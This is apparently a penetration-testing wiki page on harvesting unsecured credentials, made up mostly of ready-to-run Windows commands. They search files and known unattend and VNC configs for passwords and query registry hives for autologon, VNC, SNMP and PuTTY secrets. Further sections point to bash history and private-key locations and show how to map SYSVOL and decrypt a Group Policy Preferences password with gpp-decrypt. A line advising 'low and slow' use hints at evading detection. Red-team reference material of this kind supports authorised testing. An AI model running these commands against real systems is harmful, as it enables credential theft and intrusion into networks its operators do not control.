# Unsecured Credentials

- [Credentials In Files](#UnsecuredCredentials-CredentialsInFiles)
- [Credentials in Registry](#UnsecuredCredentials-CredentialsinRegistry)
- [Bash History](#UnsecuredCredentials-BashHistory)
- [Private Keys](#UnsecuredCredentials-PrivateKeys)
- [Group Policy Preferences](#UnsecuredCredentials-GroupPolicyPreferences)

# Credentials In Files

Customise for low and slow.

```
select-string -path c:\users\*.txt -pattern password
findstr /si password *.txt
findstr /si password *.xml
findstr /si password *.ini
findstr /si password *.*

#Find all those strings in config files.
cmd /c dir /s *pass* == *cred* == *vnc* == *.config*

# Find all passwords in all files.
findstr /spin "password" *.*
```

Common files

```
c:\sysprep.inf
c:\sysprep\sysprep.xml
c:\unattend.xml
%WINDIR%\Panther\Unattend\Unattended.xml
%WINDIR%\Panther\Unattended.xml

dir c:\*vnc.ini /s /b
dir c:\*ultravnc.ini /s /b 
dir c:\ /s /b | findstr /si *vnc.ini
```

# Credentials in Registry

Example commands to find Registry keys related to password information: <https://pentestlab.blog/2017/04/19/stored-credentials/>

```
# Local Machine Hive:
reg query HKLM /f password /t REG_SZ /s

#Current User Hive:
reg query HKCU /f password /t REG_SZ /s

# VNC
reg query "HKCU\Software\ORL\WinVNC3\Password"

# Windows autologin
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"

# SNMP Paramters
reg query "HKLM\SYSTEM\Current\ControlSet\Services\SNMP"

# Putty
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions"

# Search for password in registry
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

[Dumping secrets from the registry](/display/STA/Dumping+secrets+from+the+registry) can be utilised to get a list of all system secrets.

# Bash History

~/.bash\_\* files

# Private Keys

Common key and certificate file extensions include: .key, .pgp, .gpg, .ppk., .p12, .pem, .pfx, .cer, .p7b, .asc

Look in common key directories, such as ~/.ssh for SSH keys on \* nix-based systems or C:\Users\(username)\.ssh\ on Windows

# Group Policy Preferences

Adversaries may attempt to find unsecured credentials in Group Policy Preferences (GPP). GPP are tools that allow administrators to create domain policies with embedded credentials. These policies allow administrators to set local accounts. These group policies are stored in SYSVOL on a domain controller. This means that any domain user can view the SYSVOL share and decrypt the password (using the AES key that has been made public).

The following tools and scripts can be used to gather and decrypt the password file from Group Policy Preference XML files:

- Metasploit’s post exploitation module: `post/windows/gather/credentials/gpp`
- Get-GPPPassword
- gpprefdecrypt.py

On the SYSVOL share, adversaries may use the following command to enumerate potential GPP XML files.

```
net use X: \\DC01\SysVol
dir /s *.xml

# Search for encrypted password
type X:\examplead.lan\Policies\{69BCC2AD-B7E5-4E02-833D-- DBFDD19E7EB4}\Machine\Preferences\Groups\Groups.xml

# Decrypt password
gpp-decrypt 0cU/uGQrF5Xfhm61HAK8wFlfYce2W6ODQAeI957VrqY
```